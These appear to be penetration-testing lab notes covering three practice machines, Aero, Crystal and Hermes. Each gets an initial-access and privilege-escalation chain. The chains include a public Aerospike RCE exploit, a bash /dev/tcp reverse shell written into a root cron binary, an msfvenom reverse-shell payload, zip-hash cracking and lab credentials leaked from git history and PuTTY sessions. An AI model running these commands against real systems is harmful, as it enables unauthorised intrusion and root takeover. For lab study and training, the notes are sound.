Here are concise notes for the three machines:

---

## Aero (192.168.202.143) — Linux

**Ports:** 21, 22, 80, 81, 443, 3000-3003, 3306, 5432

**Initial Access — Aerospike RCE (CVE-2020-13151)**

- Port 3003 → Aerospike Database 5.1.0.3
- `python cve2020-13151.py --ahost <IP> --netcatshell --lhost=<LHOST> --lport=3000`
- Catch shell on `rlwrap nc -nlvp 3000` → shell as `aero`

**PrivEsc — Writable cron binary**

- linpeas → cron runs `/root/aerospike.sh` as root every minute, calls `/opt/aerospike/bin/asadm`
- pspy64 confirms `asadm` runs as UID=0
- `asadm` is owned/writable by `aero`
- Overwrite it: `echo "/bin/bash -c 'bash -i >& /dev/tcp/<LHOST>/443 0>&1'" > /opt/aerospike/bin/asadm`
- Catch root shell on `nc -nlvp 443`

---

## Crystal (192.168.202.144) — Linux

**Ports:** 21, 22, 80

**Initial Access — Exposed .git repo**

- nmap → `/.git/` accessible on port 80
- `wget -r http://<IP>/.git/`
- `git log` → find commit with "Security Update"
- `git show <commit hash>` → leaks `stuart:BreakingBad92`
- `ssh stuart@<IP>` → shell as stuart

**PrivEsc — Backup zip → credential chain**

- linpeas → `/opt/backup/` has zip files owned by stuart
- `scp` zips to Kali; `sitebackup3.zip` is password-protected
- `zip2john sitebackup3.zip > hash.txt && john --wordlist=rockyou.txt hash.txt` → password: `codeblue`
- `7z x sitebackup3.zip` → extract Joomla backup
- `grep -r -i 'passw' joomla/` → `configuration.php` leaks secret `Ee24zIK4cDhJHL4H`
- Try as password for user `chloe` → `su chloe` works
- `sudo -l` → chloe has `(ALL:ALL) ALL` → `sudo su -` → root

---

## Hermes (192.168.202.145) — Windows

**Ports:** 80, 135, 139, 445, 1978, 3389, 161/udp

**Initial Access — Unisql RCE (EDB-49601)**

- Port 1978 → vulnerable service
- `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=4444 -f exe -o payload.exe`
- Host payload: `python -m http.server 8000`
- `python2 49601 <IP> <LHOST>:8000 payload.exe`
- Catch shell on `rlwrap nc -nlvp 4444`

**PrivEsc — PuTTY registry creds**

- WinPEAS → PuTTY saved session for `zachary` contains plaintext password: `Th3R@tC@tch3r`
- `xfreerdp3 /u:zachary /p:'Th3R@tC@tch3r' /v:<IP>` → RDP as zachary (Administrator access)